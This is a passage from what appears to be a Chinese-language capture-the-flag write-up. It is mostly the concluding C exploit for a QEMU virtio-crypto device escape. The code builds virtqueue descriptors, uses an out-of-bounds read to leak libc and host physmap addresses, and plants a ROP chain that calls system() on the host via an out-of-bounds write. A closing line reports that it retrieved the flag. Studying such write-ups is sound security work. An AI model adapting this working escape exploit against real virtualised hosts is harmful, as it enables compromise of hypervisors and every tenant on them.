	ctrl_header->u.sym_create_session.u.cipher.para.algo = VIRTIO_CRYPTO_CIPHER_AES_ECB;
	ctrl_header->u.sym_create_session.u.cipher.para.op = VIRTIO_CRYPTO_OP_ENCRYPT;
	ctrl_header->u.sym_create_session.u.cipher.para.keylen = 0x10;

	desc[0].flags = VRING_DESC_F_NEXT;
    desc[0].addr = gva_to_gpa(ctrl_header);
    desc[0].len = 0x100;
    desc[0].next = 1;

	desc[1].flags = VRING_DESC_F_WRITE;
    desc[1].addr = gva_to_gpa(read_buf);
    desc[1].len = 0x20;
    desc[1].next = 0;

	ctrl_header = buf + 0x300;
	ctrl_header->header.opcode  = VIRTIO_CRYPTO_CIPHER_CREATE_SESSION;
	ctrl_header->u.sym_create_session.op_type = VIRTIO_CRYPTO_SYM_OP_CIPHER;
	ctrl_header->u.sym_create_session.u.cipher.para.algo = VIRTIO_CRYPTO_CIPHER_AES_ECB;
	ctrl_header->u.sym_create_session.u.cipher.para.op = VIRTIO_CRYPTO_OP_DECRYPT;
	ctrl_header->u.sym_create_session.u.cipher.para.keylen = 0x10;

	desc[2].flags = VRING_DESC_F_NEXT;
    desc[2].addr = gva_to_gpa(ctrl_header);
    desc[2].len = 0x100;
    desc[2].next = 3;

	desc[3].flags = VRING_DESC_F_WRITE;
    desc[3].addr = gva_to_gpa(read_buf);
    desc[3].len = 0x20;
    desc[3].next = 0;

	mmio_write(0x3004, 0);
}

void cipher_en(void *data_buf, int len){
	avail->idx = ++vq_avail_idx;
    avail->ring[vq_last_avail_idx ++] = 0;

	op_data->header.opcode = VIRTIO_CRYPTO_CIPHER_ENCRYPT;
	op_data->header.session_id = 0;
	op_data->u.sym_req.op_type = VIRTIO_CRYPTO_SYM_OP_CIPHER;
	op_data->u.sym_req.u.cipher.para.src_data_len = len;
	op_data->u.sym_req.u.cipher.para.dst_data_len = len;

	void *encode_data = (void*)op_data + sizeof(struct virtio_crypto_op_data_req);
	memcpy(encode_data, data_buf, len);

    desc[0].flags = VRING_DESC_F_NEXT;
    desc[0].addr = gva_to_gpa(op_data);
    desc[0].len = 0xc00;
    desc[0].next = 1;

    desc[1].flags = VRING_DESC_F_WRITE;
    desc[1].addr = gva_to_gpa(read_buf);
    desc[1].len = 0xc00;
    desc[1].next = 0;

	mmio_write(0x3000, 0);

}

void cipher_de(void *data_buf, int len){
	avail->idx = ++vq_avail_idx;
    avail->ring[vq_last_avail_idx ++] = 0;

	op_data->header.opcode = VIRTIO_CRYPTO_CIPHER_DECRYPT;
	op_data->header.session_id = 1;
	op_data->u.sym_req.op_type = VIRTIO_CRYPTO_SYM_OP_CIPHER;
	op_data->u.sym_req.u.cipher.para.src_data_len = len;
	op_data->u.sym_req.u.cipher.para.dst_data_len = len;

	void *decode_data = (void*)op_data + sizeof(struct virtio_crypto_op_data_req);
	memcpy(decode_data, data_buf, len);

    desc[0].flags = VRING_DESC_F_NEXT;
    desc[0].addr = gva_to_gpa(op_data);
    desc[0].len = 0xc00;
    desc[0].next = 1;

    desc[1].flags = VRING_DESC_F_WRITE;
    desc[1].addr = gva_to_gpa(read_buf);
    desc[1].len = 0xc00;
    desc[1].next = 0;

	mmio_write(0x3000, 0);
}

void oob_write(){
	avail->idx = ++vq_avail_idx;
    avail->ring[vq_last_avail_idx ++] = 0;

	op_data->header.opcode = VIRTIO_CRYPTO_CIPHER_ENCRYPT;
	op_data->header.session_id = 1;
	op_data->u.sym_req.op_type = VIRTIO_CRYPTO_SYM_OP_CIPHER;
	op_data->u.sym_req.u.cipher.para.src_data_len = 0x5d0;
	op_data->u.sym_req.u.cipher.para.dst_data_len = 0;

	// void *payload = (void*)op_data + sizeof(struct virtio_crypto_op_data_req);
	// memcpy(payload, data_buf, len);

    desc[0].flags = VRING_DESC_F_NEXT;
    desc[0].addr = gva_to_gpa(op_data);
    desc[0].len = 0xc00;
    desc[0].next = 1;

    desc[1].flags = VRING_DESC_F_WRITE;
    desc[1].addr = gva_to_gpa(read_buf);
    desc[1].len = 0x800;
    desc[1].next = 0;

	mmio_write(0x3000, 0);

}

int main(){
    int  mmio_fd = open("/sys/devices/pci0000:00/0000:00:04.0/resource4", O_RDWR | O_SYNC);
    mmio         = mmap(0, 0x4000, PROT_READ | PROT_WRITE, MAP_SHARED, mmio_fd, 0);

    buf = mmap(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    memset(buf, 0, 0x1000);
	desc = mmap(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	memset(desc, 0, 0x1000);
	read_buf = mmap(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	memset(read_buf, 0, 0x1000);

	avail = buf;
    op_data = buf + 0x400;

    init_virtio();
	init_heap();
	sleep(1);

	oob_read();
	sleep(1);
	size_t leak_libc_addr = *(size_t*)(read_buf + 0x18);
	size_t libc_base = leak_libc_addr - 0x219ce0; //0x578d50;
	size_t system_addr = libc_base + 0x50d70;
	printf("[*] leak_libc_base_addr_is %#lx\n", libc_base);

	size_t leak_physmap_addr = *(size_t*)(read_buf + 0x28);
    size_t physmap_base = leak_physmap_addr - gva_to_gpa(op_data);
    printf("[*] leak_host_physmap_base_addr_is %#lx\n", physmap_base);

	create_session();
	sleep(1);

	//0x0000000000094ab6 : mov rdi, qword ptr [rax + 0x648] ; call qword ptr [rax + 0x640]
	//0x000000000015ff54 : call qword ptr [rdi + 0x40]
	size_t *payload = buf + 0x100;
	char *cmd = buf + 0x140;
	memcpy(cmd, "cat flag", 8);
	*(size_t*)(cmd + 0x40) = system_addr;
	payload[0] = libc_base + 0x94ab6;
	payload[4] = libc_base + 0x15ff54;
	payload[5] = physmap_base + gva_to_gpa(cmd);

	cipher_en(payload, 0x40);
	sleep(1);
	memcpy((void*)op_data + sizeof(struct virtio_crypto_op_data_req), read_buf, 0x40);

	//getchar();
	oob_write();
}
```

最后在docker环境中测试也是可以成功拿到flag

![](./images/06.webp)
